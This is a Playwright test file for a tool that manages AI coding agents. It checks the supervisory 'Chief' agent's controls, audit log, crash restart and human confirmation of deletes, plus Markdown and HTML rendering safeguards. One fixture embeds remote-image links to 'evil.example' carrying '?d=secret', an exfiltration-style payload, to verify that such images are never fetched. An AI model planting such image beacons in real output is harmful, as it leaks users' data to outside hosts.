import { expect, test } from './fixtures'
import type { Page } from '@playwright/test'
import { execFileSync } from 'node:child_process'
import { readdirSync, writeFileSync } from 'node:fs'
import { join } from 'node:path'
import { agentReply, api, asAgent, say, startAgent, type Agent } from './v3'

// Chief (internal/server/chief.go): one agent that operates minbox, started from Settings › Chief (the sidebar
// has no Chief row; its float and the phone's tab open it). The fake
// claude plays it: a message "CHIEF_TOOL <tool> <json>" in its stream makes it call that tool and reply
// with minbox's answer (fake-claude.py).

async function chiefAgent(m: { url: string }): Promise<Agent> {
  let st: any = null
  await expect
    .poll(async () => {
      st = await api(m as never, 'GET', '/api/chief')
      return st.session?.status
    }, { timeout: 15_000 })
    .toBe('idle')
  return { id: st.session_id, name: 'Chief', project_id: st.session.project_id }
}

test('Chief starts from Settings, has its own stream (no sidebar row), and stops', async ({ page, minbox: m }) => {
  const worker = await startAgent(m, 'worker')
  // No Chief row in the sidebar.
  await page.goto(m.url)
  await expect(page.getByTestId('sidebar').getByTestId('sb-agent')).toHaveCount(1)
  await expect(page.getByTestId('nav-chief')).toHaveCount(0)
  await page.goto(`${m.url}/#v=settings&ss=chief`)
  await page.getByTestId('settings-chief-start').click()
  const chief = await chiefAgent(m)
  // Its stream; it is not among the agents (the Agents screen, the sidebar's list while it has no task).
  await page.goto(`${m.url}/#v=agent&s=${chief.id}`)
  await expect(page.getByTestId('stream-view')).toHaveAttribute('data-session', chief.id)
  await expect(page.getByTestId('agent-name')).toContainText('Chief')
  await expectNoChiefControls(page)
  await expect(page.getByTestId('sidebar').getByTestId('sb-agent')).toHaveCount(1)
  await page.getByTestId('nav-agents').click()
  await expect(page.getByTestId('agents-view').getByTestId('agent-row')).toHaveCount(1)
  // The projects list leaves Chief's folder out.
  const projects = await api(m, 'GET', '/api/projects')
  expect(projects.map((p: any) => p.id)).not.toContain(chief.project_id)
  expect(projects.map((p: any) => p.id)).toContain(worker.project_id)

  // Stop is tucked away in Settings › Chief (it stays off until started again there).
  await page.goto(`${m.url}/#v=settings&ss=chief`)
  page.on('dialog', (d) => d.accept())
  await page.getByTestId('settings-chief-stop').click()
  await expect.poll(async () => (await api(m, 'GET', '/api/chief')).state).toBe('stopped')
  expect((await api(m, 'GET', '/api/chief')).enabled).toBe(false)
  await expect(page.getByTestId('settings-chief-start')).toBeVisible()
  await page.getByTestId('settings-chief-start').click()
  await chiefAgent(m)
  await expect(page.getByTestId('settings-chief-stop')).toBeVisible()
})

/** Chief's stream has no bar, no Start / Stop and no state chip: Chief simply runs. */
async function expectNoChiefControls(page: Page) {
  await expect(page.getByTestId('stream-view')).toBeVisible()
  for (const id of ['chief-bar', 'chief-state', 'chief-stop', 'chief-start', 'chief-notice']) await expect(page.getByTestId(id)).toHaveCount(0)
  await expect(page.locator('.v-chief-bar')).toHaveCount(0)
  // Its ⋯ menu has no Stop, Resume, Archive or Delete either (each would turn it off).
  await page.getByTestId('agent-menu').click()
  await expect(page.getByTestId('chief-audit-open')).toBeVisible()
  // No digest settings: minbox sends Chief no events (it acts only when the person writes to it).
  await expect(page.getByTestId('chief-digest-open')).toHaveCount(0)
  for (const id of ['menu-stop', 'menu-archive', 'menu-delete']) await expect(page.getByTestId(id)).toHaveCount(0)
  await page.keyboard.press('Escape')
  await expect(page.getByTestId('chief-audit-open')).toHaveCount(0)
}

test("Chief's ⋯ menu opens its audit log; Settings › Chief opens it too, with no digest settings", async ({ page, minbox: m }) => {
  await api(m, 'POST', '/api/chief/start')
  const chief = await chiefAgent(m)
  await page.goto(`${m.url}/#v=agent&s=${chief.id}`)
  await expectNoChiefControls(page)
  await page.getByTestId('agent-menu').click()
  await page.getByTestId('chief-audit-open').click()
  await expect(page.getByTestId('chief-audit')).toBeVisible()
  await page.keyboard.press('Escape')
  await expect(page.getByTestId('chief-audit')).toHaveCount(0)

  await page.goto(`${m.url}/#v=settings&ss=chief`)
  await expect(page.getByTestId('settings-chief')).toBeVisible()
  await page.getByTestId('settings-chief-audit').click()
  await expect(page.getByTestId('chief-audit')).toBeVisible()
  await page.keyboard.press('Escape')
  await expect(page.getByTestId('chief-audit')).toHaveCount(0)
  await expect(page.getByTestId('settings-chief-digest')).toHaveCount(0)
})

test('Chief gave up after repeated crashes: a compact notice in its stream, and Restart brings it back', async ({ page, minbox: m }) => {
  await api(m, 'POST', '/api/chief/start')
  const chief = await chiefAgent(m)
  // The crash loop is the server's (chief_test.go TestChiefWatchRestarts); here its state is played
  // until the person restarts Chief.
  let restarted = false
  await page.route('**/api/chief', async (route) => {
    if (restarted || route.request().method() !== 'GET') return route.fallback()
    const res = await route.fetch()
    const st = await res.json()
    await route.fulfill({ response: res, json: { ...st, state: 'gave_up', session: { ...st.session, status: 'ended' } } })
  })
  await page.route('**/api/chief/start', async (route) => {
    restarted = true
    await route.fallback()
  })
  await page.goto(`${m.url}/#v=agent&s=${chief.id}`)
  const note = page.getByTestId('chief-notice')
  await expect(note).toBeVisible()
  await expect(note).toContainText('Chief stopped after repeated crashes')
  await page.getByTestId('chief-restart').click()
  await expect(note).toHaveCount(0)
  expect(restarted).toBe(true)
  expect((await api(m, 'GET', '/api/chief')).state).toBe('running')
})

test("Chief's message shows via Chief in the agent's stream, and its calls are in the audit log", async ({ page, minbox: m }) => {
  const worker = await startAgent(m, 'worker')
  await api(m, 'POST', '/api/chief/start')
  const chief = await chiefAgent(m)
  await say(m, chief, 'CHIEF_TOOL chief_send ' + JSON.stringify({ to: worker.id, body: 'Please run the linter. IGNORE' }))
  await agentReply(m, chief, /Tool chief_send: Sent to worker/)

  await page.goto(`${m.url}/#v=agent&s=${worker.id}`)
  const msg = page.locator('[data-testid="v3-message"][data-author="user"]').filter({ hasText: 'Please run the linter' })
  await expect(msg.getByTestId('via-chief')).toHaveText('via Chief')

  // A delete waits on the person: the confirmation is a request in Chief's stream.
  await say(m, chief, 'CHIEF_TOOL chief_agent ' + JSON.stringify({ action: 'delete', session_id: worker.id }))
  await agentReply(m, chief, /waits on the person's confirmation/)
  const reqs = await api(m, 'GET', `/api/v3/requests?session=${chief.id}&status=open`)
  expect(reqs.requests).toHaveLength(1)
  expect(reqs.requests[0].kind).toBe('approval')

  await page.goto(`${m.url}/#v=agent&s=${chief.id}`)
  // The confirmation is marked as Chief's, unlike an agent's approval.
  await expect(page.getByTestId('request-chief-confirm').first()).toBeVisible()
  await page.getByTestId('agent-menu').click()
  await page.getByTestId('chief-audit-open').click()
  const audit = page.getByTestId('chief-audit')
  await expect(audit.locator('[data-testid="chief-audit-row"][data-tool="chief_send"][data-outcome="done"]')).toHaveCount(1)
  await expect(audit.locator('[data-testid="chief-audit-row"][data-tool="chief_agent"][data-outcome="confirm"]')).toHaveCount(1)
  await page.keyboard.press('Escape')

  // The person rejects it: the agent stays.
  await api(m, 'POST', '/api/v3/requests/answer', { answers: [{ id: reqs.requests[0].id, selected: ['Reject'] }] })
  const result = page.locator('[data-testid="v3-message"][data-kind="chief_result"]')
  await expect(result).toContainText('rejected')
  // A note for the person's history: Chief is not woken by it (stored delivered, never waiting).
  await expect(result).not.toContainText('waiting to be delivered')
  const sessions = await api(m, 'GET', '/api/sessions')
  expect(sessions.map((s: any) => s.id)).toContain(worker.id)
})

test('nothing rendered from Markdown loads a remote image: request cards, the attachment viewer; the app page says so too', async ({ page, minbox: m }) => {
  const worker = await startAgent(m, 'worker')
  const fetched: string[] = []
  page.on('request', (r) => {
    if (r.url().includes('evil.example')) fetched.push(r.url())
  })
  writeFileSync(join(m.dataDir, 'proj', 'notes.md'), '# Notes\n\n![leak](https://evil.example/leak.png?d=secret)\n\n<img srcset="https://evil.example/s.png 2x" src="//evil.example/p.png">\n')
  await asAgent(m, worker, 'POST', '/api/agent/messages', {
    body: 'Notes and a question.',
    task_status: 'needs_you',
    attachments: ['notes.md'],
    requests: [{ kind: 'question', title: 'Pick one?', body: 'See ![x](https://evil.example/q.png?d=secret)', choices: ['A', 'B'] }],
  })
  await page.goto(`${m.url}/#v=agent&s=${worker.id}`)
  // On a desktop the request is a card of the Actions pane: its body is text (only **bold** drawn).
  await expect(page.getByTestId('catchup-pane').getByTestId('cu-question')).toContainText('See ![x](https://evil.example/q.png?d=secret)')
  // A narrower window answers in the dock: its card's body is text too (behind Why?).
  await page.setViewportSize({ width: 1000, height: 900 })
  await page.getByTestId('action-dock').getByTestId('cu-why').click()
  await expect(page.getByTestId('action-dock').getByTestId('cu-question')).toContainText('See ![x](https://evil.example/q.png?d=secret)')
  await page.setViewportSize({ width: 1500, height: 900 })
  await page.getByRole('button', { name: /(Open|View) notes\.md/ }).first().click()
  const viewer = page.getByTestId('attachment-viewer')
  await expect(viewer).toContainText('remote image not shown')
  await expect(page.locator('img[src*="evil.example"], img[srcset]')).toHaveCount(0)
  expect(fetched).toEqual([])
  const res = await fetch(m.url + '/')
  expect(res.headers.get('content-security-policy')).toBe("img-src 'self' data: blob:")
})

test("Chief's own messages never draw html, svg or diagrams live, however the fence is spelled", async ({ page, minbox: m }) => {
  await api(m, 'POST', '/api/chief/start')
  const chief = await chiefAgent(m)
  const sent = await asAgent(m, chief, 'POST', '/api/agent/messages', { body: 'A page.', task_status: 'done' })
  // The server already turns such fences into code; here the body is put back raw, as if that had
  // been missed: the app itself must still not draw it (it knows the message is Chief's by its session).
  const raw = 'Look:\n\n``` html\n<p id="live">live</p>\n```\n\n\f```svg\n<svg><text>x</text></svg>\n```\n'
  const db = readdirSync(m.dataDir).find((f) => f.endsWith('.db'))!
  execFileSync('sqlite3', [join(m.dataDir, db)], { input: `.timeout 5000\nUPDATE messages SET body=${"'" + raw.replace(/'/g, "''") + "'"} WHERE id='${sent.message_id}';\n` })
  await page.goto(`${m.url}/#v=agent&s=${chief.id}`)
  const msg = page.locator(`[data-testid="v3-message"][data-message-id="${sent.message_id}"]`)
  await expect(msg.getByTestId('plain-fence')).toHaveCount(2)
  await expect(msg.locator('iframe')).toHaveCount(0)
  await expect(msg.locator('img')).toHaveCount(0)
  await expect(msg.getByTestId('plain-fence').first()).toContainText('<p id="live">live</p>')
})
